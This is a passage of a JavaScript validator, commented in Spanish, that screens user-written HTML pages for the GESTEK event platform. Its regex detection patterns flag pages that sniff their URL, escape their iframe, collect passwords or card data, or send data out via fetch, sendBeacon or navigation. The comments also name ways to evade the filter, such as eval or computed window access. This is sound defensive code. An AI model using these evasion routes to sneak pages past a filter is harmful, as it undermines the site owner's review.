  for (const [re, que] of [[NAV_ASIGNA, 'asignar location'], [NAV_ASIGNA_PROP, 'asignar location'], [NAV_LLAMA, 'location.assign/replace'], [NAV_ABRE, 'window.open']]) {
    for (const m of texto.matchAll(re)) {
      if (!SOLO_ANCLA.test(m[1].trim())) return que;
    }
  }
  for (const [re, que] of NAV_RODEOS) {
    if (re.test(texto)) { re.lastIndex = 0; return que; }
    re.lastIndex = 0;
  }
  for (const m of texto.matchAll(ACCESO_CALCULADO)) {
    if (!LITERAL_INOCUO.test(m[1])) return 'acceso calculado a window[…]';
  }
  return null;
}

/* La página tiene que portarse IGUAL en la vista previa que publicada: lo
   que el dueño aprueba es lo que ve. Una página que mire dónde está (la URL
   del marco, `vista_previa`) para ramificar rompe eso, y se rechaza. Leer
   `location.hash` sí vale (anclas). Igual que navegaFuera, es MITIGACIÓN, no
   garantía: la CSP permite 'unsafe-eval' y un código ofuscado (eval de una
   cadena armada, `window[k]`…) lo esquiva; la fecha o un temporizador largo
   también pueden ramificar, y eso sólo se avisa. Todas las expresiones son
   lineales (cuantificadores acotados). */
/* `ownerDocument` es el documento de cualquier nodo
   (document.currentScript.ownerDocument.location): lo mismo que `document`. */
const LOC = String.raw`(?:(?:window|document|ownerDocument|self|globalThis)\s{0,20}\.\s{0,20})?location`;
const MIRA_DONDE_ESTA = new RegExp([
  String.raw`\bvista_previa\b|pagina-html\\{0,2}\/borrador|vista-previa\\{0,2}\/`,
  /* location.pathname/href/…, también con corchetes. */
  String.raw`(?<![\w$])` + LOC + String.raw`\s{0,20}(?:\.\s{0,20}(?:pathname|href|search|origin|host|hostname|toString|valueOf|ancestorOrigins)\b|\[\s{0,20}["'](?:pathname|href|search|origin|host|hostname)["'])`,
  String.raw`\b(?:document|ownerDocument)\s{0,20}\.\s{0,20}(?:URL|documentURI|referrer)\b`,
  /* Cualquier nodo tiene baseURI (document.currentScript.baseURI…). */
  String.raw`\bbaseURI\b|\bancestorOrigins\b`,
  /* La URL por la tabla de rendimiento: getEntriesByType('navigation')[0].name. */
  String.raw`\bperformance\s{0,20}\.\s{0,20}getEntries(?:ByType|ByName)?\b`,
  /* location convertido en texto: String(location), JSON.stringify(location),
     new URL(location), encodeURI(location)… y `${location}`. */
  String.raw`(?<![\w$.])(?:String|JSON\s{0,20}\.\s{0,20}stringify|URL|encodeURI(?:Component)?|escape)\s{0,20}\(\s{0,20}` + LOC + String.raw`\s{0,20}[),]`,
  String.raw`\$\{\s{0,20}` + LOC + String.raw`\s{0,20}\}`,
  /* window.location / document.location / self.location como VALOR: ni seguido
     de una propiedad (location.hash sí vale) ni asignado (eso es navegar y lo
     mira navegaFuera). */
  String.raw`(?:(?<![\w$.])(?:window|document|self|globalThis)|\bownerDocument)\s{0,20}\.\s{0,20}location\b(?!\s{0,20}(?:[.\[]|=(?!=)))`,
].join('|'));
/* Lo mismo con `location` a secas, sólo dentro de los <script>: en el texto de
   la página «location» es una palabra («Event location + map»). Concatenado
   (''+location, location+''), pasado como argumento (f(location)) o recorrido
   (for (k in location)). */
const MIRA_DONDE_ESTA_CODIGO = new RegExp([
  String.raw`(?<![\w$.'"\x60])` + LOC + String.raw`\s{0,20}\+(?![+=])`,
  String.raw`\+\s{0,20}` + LOC + String.raw`(?![\w$'"\x60]|\s{0,20}[.\[=])`,
  String.raw`[(,]\s{0,20}` + LOC + String.raw`\s{0,20}[),]`,
  String.raw`\bin\s{1,20}` + LOC + String.raw`\b(?!\s{0,20}[.\[])`,
].join('|'));
const TEMPORIZADOR = /\bset(?:Timeout|Interval)\s{0,20}\(/g;
const DATE_COMPARA = /(?:\bDate\s{0,20}\.\s{0,20}now\s{0,20}\(\s{0,20}\)|\bnew\s{1,20}Date\s{0,20}\([^()\n]{0,80}\)(?:\s{0,20}\.\s{0,20}get\w{0,20}\s{0,20}\(\s{0,20}\))?)\s{0,20}(?:[<>]=?|[!=]==?)|(?:(?<![=>-])[<>]=?|[!=]==?)\s{0,20}(?:\bDate\s{0,20}\.\s{0,20}now\b|\bnew\s{1,20}Date\b)/;
const MAX_TEMPORIZADORES = 500;

/* El retardo LITERAL más largo de un setTimeout/setInterval (ms), o 0. Mira
   hasta 4000 caracteres tras el `(` buscando `, <número>)` a profundidad 0;
   con una función en línea larga no lo encuentra, y no pasa nada: es un aviso. */
function temporizadorLargo(texto) {
  let n = 0, max = 0;
  for (const m of texto.matchAll(TEMPORIZADOR)) {
    if (++n > MAX_TEMPORIZADORES) break;
    let prof = 0;
    const fin = Math.min(texto.length, m.index + m[0].length + 4000);
    for (let i = m.index + m[0].length; i < fin; i++) {
      const c = texto[i];
      if (c === '(' || c === '[' || c === '{') prof++;
      else if (c === ')' || c === ']' || c === '}') { if (prof === 0) break; prof--; }
      else if (c === ',' && prof === 0) {
        const r = /^\s{0,20}(\d[\d_]{0,15}(?:\.\d{1,6})?(?:e\d{1,3})?)\s{0,20}(?:[,)])/i.exec(texto.slice(i + 1, i + 60));
        if (r) max = Math.max(max, Number(r[1].replace(/_/g, '')));
        break;
      }
    }
  }
  return max;
}

function revisarHtml(html, datos = {}) {
  const errores = [];
  const avisos = [];
  const texto = typeof html === 'string' ? html : '';
  const caracteres = texto.length;
  const bytes = bytesUtf8(texto);
  const resumen = {
    caracteres, bytes, anclas: [], botones: [], boletas_sin_boton: [],
    destinos_usados: [], scripts_externos: [], imagenes: [], checklist: [],
  };

  if (!texto.trim()) {
    errores.push('El HTML está vacío.');
    return { ok: false, errores, avisos, resumen };
  }
  /* El tamaño, ANTES de cualquier expresión: lo que no se puede guardar no
     se analiza. */
  if (caracteres > MAX_HTML) {
    errores.push(`El HTML mide ${caracteres.toLocaleString('es-CO')} caracteres y el máximo son ${MAX_HTML.toLocaleString('es-CO')}. Saca las imágenes en base64 y enlázalas por URL.`);
  }
  if (bytes > MAX_HTML_BYTES) {
    errores.push(`El HTML pesa ${Math.ceil(bytes / 1024)} KB y el máximo son ${MAX_HTML_BYTES / 1024} KB. Quita imágenes en base64 o texto repetido.`);
  }
  if (errores.length) return { ok: false, errores, avisos, resumen };

  const { marcado, scripts: codigoScripts } = separarScripts(texto);

  /* ── Una pasada por las etiquetas (fuera de los <script>) ── */
  const boletas = Array.isArray(datos.boletas) ? datos.boletas : [];
  const agenda = Array.isArray(datos.agenda) ? datos.agenda : [];
  const idsBoleta = new Set(boletas.map(b => String(b.id)));
  const idsSesion = new Set(agenda.map(s => String(s.id)));
  const anclas = new Set();
  const botones = [];
  const scriptsExternos = [];
  const imagenes = [];
  let viewport = false;
  let clasePantalla = false;

  for (const m of marcado.matchAll(/<([a-z][\w-]{0,63})(?![\w-])([^<>]*)>/gi)) {
    const tag = m[1].toLowerCase();
    const attrs = m[2];
    if (!attrs.trim()) continue;
    const a = leerAtributos(attrs);
    const v = (k) => (a.has(k) ? a.get(k) : null);

    if (tag === 'input' && (v('type') || '').trim().toLowerCase() === 'password') {
      errores.push('La página no puede pedir contraseñas (<input type="password">). El inicio de sesión lo pone GESTEK.');
    }
    if (/^\s*cc-/i.test(v('autocomplete') || '')
      || ((tag === 'input' || tag === 'select' || tag === 'textarea')
        && /tarjeta|cvv|cc-number/i.test(`${v('name') || ''} ${v('id') || ''}`))) {
      errores.push('La página no puede pedir datos de tarjeta. El pago lo hace GESTEK: usa data-gestek="registrar".');
    }
    if (tag === 'form' && /^\s*(?:https?:)?\/\//i.test(v('action') || '')) {
      errores.push('Un <form> no puede enviar a una URL externa (form action="https://…"). Los formularios los pinta GESTEK.');
    }
    if (tag === 'meta') {
      if (/^\s*refresh/i.test(v('http-equiv') || '')) errores.push('No uses <meta http-equiv="refresh">: la página no puede redirigir.');
      if (/^\s*viewport\s*$/i.test(v('name') || '')) viewport = true;
    }
    const id = v('id');
    if (id && anclas.size < 200 && /^[^"'\s>]{1,64}$/.test(id)) anclas.add(id);
    if (CLASE_PANTALLA.test(v('class') || '')) clasePantalla = true;
    if (tag === 'script' && v('src')) scriptsExternos.push(v('src'));
    if (tag === 'img' && v('src')) imagenes.push(v('src'));

    const tipo = v('data-gestek');
    if (tipo != null && botones.length < 500) {
      const t = tipo.trim();
      if (t === 'registrar' || t === 'comprar') {
        const boleta = v('data-boleta');
        botones.push({ tipo: 'registrar', ...(boleta ? { boleta } : {}), resuelto: boleta ? idsBoleta.has(boleta) : boletas.length > 0 });
      } else if (t === 'inscribir') {
        const sesion = v('data-sesion');
        botones.push({ tipo: 'inscribir', ...(sesion ? { sesion } : {}), resuelto: Boolean(sesion && idsSesion.has(sesion)) });
      } else {
        botones.push({ tipo: 'abrir', destino: t, resuelto: DESTINOS.includes(t) });
      }
    }
  }

  /* ── Sobre el texto entero (scripts incluidos) ── */
  for (const m of texto.matchAll(/data:image\/[a-z0-9.+-]{1,40};base64,([A-Za-z0-9+/=\s]+)/gi)) {
    if (m[1].length > MAX_BASE64) {
      errores.push(`Hay una imagen en base64 de ${Math.ceil(m[1].length / 1024)} KB (el máximo son 20 KB). Usa las imágenes del evento (ver_imagenes_evento), SVG en línea o CSS.`);
      break;
    }
  }
  if (/\bwindow\s*\.\s*top\b|\btop\s*\.\s*location\b|\bparent\s*\.\s*location\b/.test(texto)) {
    errores.push('No uses window.top, top.location ni parent.location: la página no puede salir de su marco. Usa GESTEK.abrir(destino).');
  }
  if (MIRA_DONDE_ESTA.test(texto) || MIRA_DONDE_ESTA_CODIGO.test(codigoScripts)) {
    errores.push('La página no puede mirar dónde está (location.pathname/href/search, document.URL, `vista_previa`, la ruta del borrador) para decidir qué pintar: tiene que portarse igual en la vista previa que publicada, porque el dueño aprueba lo que ve. Para anclas usa location.hash o GESTEK.irA(id); para enlazar el evento, GESTEK.abrir(destino).');
  }
  /* Los avisos de tiempo, sólo sobre el código de los <script> (en el
     marcado, el `>` de una etiqueta parecería una comparación). */
  const retardo = temporizadorLargo(codigoScripts);
  if (retardo > 60000) {
    avisos.push(`Hay un setTimeout/setInterval de ${Math.round(retardo / 1000)} s. Un retardo de más de un minuto hace que la página cambie después de que el dueño la revisó en la vista previa; si es para refrescar datos, usa GESTEK.on("datos", …).`);
  }
  if (DATE_COMPARA.test(codigoScripts)) {
    avisos.push('La página compara con la fecha actual (Date.now(), new Date()). Si cambia lo que pinta según el día, el dueño no lo ve en la vista previa: que sea sólo para cosas visibles como una cuenta regresiva.');
  }
  const navega = navegaFuera(texto);
  if (navega) {
    errores.push(`La página no puede navegar su marco ni abrir ventanas (${navega}): sería una salida de datos fuera de GESTEK. El filtro es amplio a propósito: no guardes location en variables ni uses window[…] calculado. Para enlaces de fuera usa GESTEK.externo(url) o <a href="https://…"> (los abre GESTEK tras confirmar); para moverte dentro, location.hash = '#ancla' o GESTEK.irA(id).`);
  }
  /* 100vh dentro del marco: el alto del marco. El puente ajusta el marco al
     contenido, el contenido vuelve a medir el marco… y crece sin fin. */
  let vhAlto = clasePantalla || CLASE_PANTALLA.test(texto);
  if (!vhAlto) for (const m of texto.matchAll(ALTO_VH)) { if (vhDe100(m[1])) { vhAlto = true; break; } }
  if (!vhAlto) for (const m of texto.matchAll(ALTO_VH_JS)) { if (vhDe100(m[1])) { vhAlto = true; break; } }
  if (vhAlto) {
    errores.push('No uses height/min-height de 100vh (ni h-screen, min-h-screen, h-dvh…) en el contenedor principal ni en ninguna sección: dentro del marco 100vh es el alto del propio marco y la página crece sin fin. Usa var(--gestek-vh) (el alto de la ventana del visitante), p. ej. min-height: var(--gestek-vh).');
  }

  for (const m of texto.matchAll(/GESTEK\s*\.\s*(registrar|comprar)\s*\(\s*["']([^"'\n]{1,64})["']/g)) {
    if (botones.length >= 500) break;
    botones.push({ tipo: 'registrar', boleta: m[2], resuelto: idsBoleta.has(m[2]) });
  }
  for (const m of texto.matchAll(/GESTEK\s*\.\s*inscribir\s*\(\s*["']([^"'\n]{1,64})["']/g)) {
    if (botones.length >= 500) break;
    botones.push({ tipo: 'inscribir', sesion: m[1], resuelto: idsSesion.has(m[1]) });
  }
  for (const m of texto.matchAll(/GESTEK\s*\.\s*abrir\s*\(\s*["']([^"'\n]{1,64})["']/g)) {
    if (botones.length >= 500) break;
    botones.push({ tipo: 'abrir', destino: m[1], resuelto: DESTINOS.includes(m[1]) });
  }
  resumen.anclas = [...anclas];
  resumen.botones = botones.slice(0, 200);

  for (const b of botones) {
    if (b.tipo === 'registrar' && b.boleta && !b.resuelto) avisos.push(`La boleta «${b.boleta}» no existe o no es pública: ese botón no abrirá nada. Usa los ids de GESTEK.evento.boletas.`);
    if (b.tipo === 'inscribir' && !b.resuelto) avisos.push(`La sesión «${b.sesion || '(sin id)'}» no está en la agenda: ese botón no abrirá nada.`);
    if (b.tipo === 'abrir' && !b.resuelto) avisos.push(`El destino «${b.destino}» no existe. Los válidos: ${DESTINOS.join(', ')}.`);
  }
  resumen.destinos_usados = unicos(botones.filter(b => b.tipo === 'abrir' && b.resuelto).map(b => b.destino));

  /* Las boletas se pueden pintar desde GESTEK.evento.boletas: si el HTML lo
     hace, cuenta como que todas tienen botón. */
  const pintaBoletas = /GESTEK\s*\.\s*evento\s*\.\s*boletas|evento\s*\.\s*boletas|\.boletas\b/.test(texto)
    && /GESTEK\s*\.\s*(registrar|comprar)\s*\(|data-gestek\s*=\s*["'](registrar|comprar)/.test(texto);
  const conBoton = new Set(botones.filter(b => b.tipo === 'registrar' && b.boleta).map(b => b.boleta));
  resumen.boletas_sin_boton = pintaBoletas ? [] : boletas
    .filter(b => (b.estado === 'disponible' || b.estado === 'pocas') && !conBoton.has(String(b.id)))
    .map(b => String(b.id));

  if (!viewport) {
    avisos.push('Falta <meta name="viewport" content="width=device-width,initial-scale=1">: en el celular se verá diminuta.');
  }
  if (!vhAlto && /\b100[dsl]?vh\b|position\s*:\s*fixed/i.test(texto)) {
    avisos.push('Evita 100vh y position:fixed: dentro del marco miden el alto de la página entera. Usa var(--gestek-vh).');
  }
  if (/(?:fetch|XMLHttpRequest)\b[\s\S]{0,200}?(?:\/eventos\/|\/api\/|\/mcp\b)/i.test(texto)) {
    avisos.push('No llames a la API de GESTEK con fetch/XMLHttpRequest (falla: origen opaco). Usa GESTEK.datos().');
  } else if (/\bfetch\s*\(|\bXMLHttpRequest\b|\bnew\s+WebSocket\b|\bsendBeacon\b/.test(texto)) {
    avisos.push('fetch, XMLHttpRequest, WebSocket y sendBeacon no funcionan (connect-src \'none\'): los datos llegan con GESTEK.datos().');
  }
  if (/\blocalStorage\b|\bsessionStorage\b|document\s*\.\s*cookie/.test(texto)) {
    avisos.push('localStorage, sessionStorage y document.cookie fallan aquí (origen opaco): la página corre aislada.');
  }
  if (!/GESTEK\s*\./.test(texto) && !/data-gestek/.test(texto)) {
    avisos.push('La página no usa GESTEK ni data-gestek: nadie podría registrarse desde ella.');
  }
  const campo = pintaTercerosSinEscapar(texto);
  if (campo) {
    avisos.push(`Se pinta «${campo}» con innerHTML sin escapar: descripciones y bios las escriben terceros. Píntalas con textContent o escápalas (función esc de la plantilla).`);
  }

  resumen.scripts_externos = unicos(scriptsExternos).slice(0, 50);
  const ajenosScript = resumen.scripts_externos.filter(u => /^(?:https?:)?\/\//i.test(u)
    && !CDN_PERMITIDOS.some(c => u.toLowerCase().startsWith(`${c}/`) || u.toLowerCase() === c || u.toLowerCase().startsWith(`${c.replace(/^https:/, '')}/`)));
  if (ajenosScript.length) {
    avisos.push(`Hay scripts de CDN no permitidos (${unicos(ajenosScript.map(hostDe).filter(Boolean)).slice(0, 3).join(', ')}): no cargarán. Sólo ${CDN_PERMITIDOS.map(c => c.replace('https://', '')).join(', ')}.`);
  }
  resumen.imagenes = unicos([
    ...imagenes,
    ...[...texto.matchAll(/url\(\s*["']?(https?:\/\/[^"'()\s<>]{1,2048})["']?\s*\)/gi)].slice(0, 200).map(m => m[1]),
  ]).filter(u => !u.startsWith('data:')).slice(0, 100);

  const propios = hostsPropios(datos);
  const ajenas = resumen.imagenes.filter(u => /^https?:\/\//i.test(u) && !propios.has(hostDe(u)));
  if (ajenas.length) {
    avisos.push(`Hay ${ajenas.length} imagen(es) de otros dominios (${unicos(ajenas.map(hostDe)).slice(0, 3).join(', ')}): usa las imágenes del evento, SVG o CSS, salvo que tengas permiso.`);
  }

  /* El checklist: frases cortas para la persona que revisa. */
  const ck = resumen.checklist;
  const hayRegistro = botones.some(b => b.tipo === 'registrar') || /GESTEK\s*\.\s*(registrar|comprar)\s*\(/.test(texto);
  ck.push(hayRegistro ? 'Hay botón de registro' : 'No hay botón de registro');
  for (const id of resumen.boletas_sin_boton) {
    const b = boletas.find(x => String(x.id) === id);
    ck.push(`La boleta ${b?.nombre || id} no tiene botón`);
  }
  const pintaFecha = /fecha_inicio/.test(texto) || (datos.fecha_inicio && texto.includes(String(datos.fecha_inicio).slice(0, 10)));
  if (!pintaFecha) ck.push('No aparece la fecha del evento');
  if (resumen.anclas.includes('boletas')) ck.push('Hay ancla #boletas');
  if (/GESTEK\s*\.\s*on\s*\(\s*["']datos["']/.test(texto)) ck.push('Se repinta con GESTEK.on("datos")');

  return { ok: errores.length === 0, errores: unicos(errores), avisos: unicos(avisos), resumen };
}

module.exports = {
  MAX_HTML, MAX_HTML_BYTES, MAX_PAGINAS_HTML, MAX_HISTORIAL,
  VERSION_PUENTE, ACCIONES, DESTINOS, EVENTOS_HOST, SECCIONES, CONTEXTO_POR_DEFECTO,
  fallaPaginaHtml, revisarHtml, inyectarPuente, cabecerasPagina, documentoVistaPrevia,
  CDN_PERMITIDOS, FUENTES_PERMITIDAS, MARCOS_PERMITIDOS, SANDBOX, MAX_URL_EXTERNA, politicaPagina,
  sinHtml, puente, inyectar, contextoCompleto, bytesUtf8, jsonSeguro, codigoEnScript, separarScripts,
};
